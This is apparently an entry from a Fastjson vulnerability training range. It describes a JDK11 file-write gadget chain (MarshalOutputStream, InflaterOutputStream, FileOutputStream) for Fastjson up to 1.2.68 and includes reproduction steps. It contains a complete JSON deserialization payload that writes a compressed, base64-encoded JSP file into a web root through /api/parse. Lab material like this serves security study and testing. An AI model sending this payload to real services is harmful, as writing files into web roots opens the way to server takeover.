---
id: v168-write-jdk11
title: JDK11 File Write (MarshalOutputStream, No Extra Dependencies)
category: FastJSON <=1.2.68 File Read/Write
navLabel: JDK11 file write
navOrder: 18
learnOrder: 32
difficulty: Beginner
affected: Original scenario
scenario: v168-write-jdk11
businessEndpoint: /api/parse
businessField: prefs
summary: Knowledge base entry 1268-jdk11-writefile: file writes on newer Fastjson versions usually depend on a combination of environment components, but on JDK11 the MarshalOutputStream + InflaterOutputStream + FileOutputStream chain can be used. The data must be zlib-compressed and then base64-encoded, and limit must be calibrated against the actual compressed data.
source: 1.0.0
versions: <=1.2.68
jdks: 11
---

# JDK11 File Write (MarshalOutputStream, No Extra Dependencies)

## Overview
Knowledge base entry 1268-jdk11-writefile: file writes on newer Fastjson versions usually depend on a combination of environment components, but on JDK11 the MarshalOutputStream + InflaterOutputStream + FileOutputStream chain can be used, with no Commons-IO required. The data must be zlib-compressed and then base64-encoded, and limit must be calibrated against the actual compressed data.

## Scenario information
- Affected versions: 1.2.57~1.2.68 (knowledge base)
- JDK: 11
- Dependencies: none extra
- Range verification: passed on 1.2.68 / JDK11

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in expert mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (original scenario)
```json
{
  "@type":"java.lang.AutoCloseable",
  "@type":"sun.rmi.server.MarshalOutputStream",
  "out":{
    "@type":"java.util.zip.InflaterOutputStream",
    "out":{
      "@type":"java.io.FileOutputStream",
      "file":"poc-temp/webroot/jsp-safe/hello-jdk11-safe.jsp",
      "append":false
    },
    "infl":{
      "input":{
        "array":"eJyzUdXVdXMMDvEK9veL93LxNjSM9woOiA9wDAp2jQ8I8ndy1dVVtbNRtVVQwqIsPMgzxDXew9XHx19JQdWOCwBKXhUS",
        "limit":69
      }
    },
    "bufLen":1048576
  },
  "protocolVersion":1
}
```

## Notes
This article was imported in full from the 1.0.0 original project scenario "JDK11 File Write (MarshalOutputStream, No Extra Dependencies)" to keep the knowledge entry complete; detailed chain-level tracking can be expanded in later versions.

## Sources
- FastJSON Range 1.0.0 scenario: `v168-write-jdk11`
- Default endpoint: `/api/parse`
